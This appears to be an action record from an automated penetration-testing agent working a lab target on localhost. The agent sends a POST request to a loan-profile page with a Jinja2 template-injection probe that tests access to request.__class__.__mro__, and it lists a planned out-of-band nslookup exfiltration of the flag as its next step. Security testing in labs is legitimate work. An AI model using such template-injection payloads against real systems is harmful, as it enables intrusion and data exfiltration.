# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 验证request.__class__.__mro__是否可安全访问以绕过self限制

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 302表示request MRO可访问，500表示被拦截","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ","method":"POST","post-params":"name={% if request.__class__.__mro__[1] %}{{1}}{% endif %}\u0026lastname=Doe\u0026email=john@example.com\u0026loan_amount=10000.0\u0026loan_term_months=60\u0026monthly_payment=212.47","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32789/profile"},"human_readable_thought":"验证request.__class__.__mro__是否可安全访问以绕过self限制","identifier":"test_request_class_mro_safe","next_movements":[{"id":"try_nslookup_oob_flag","op":"doing"}]}
```

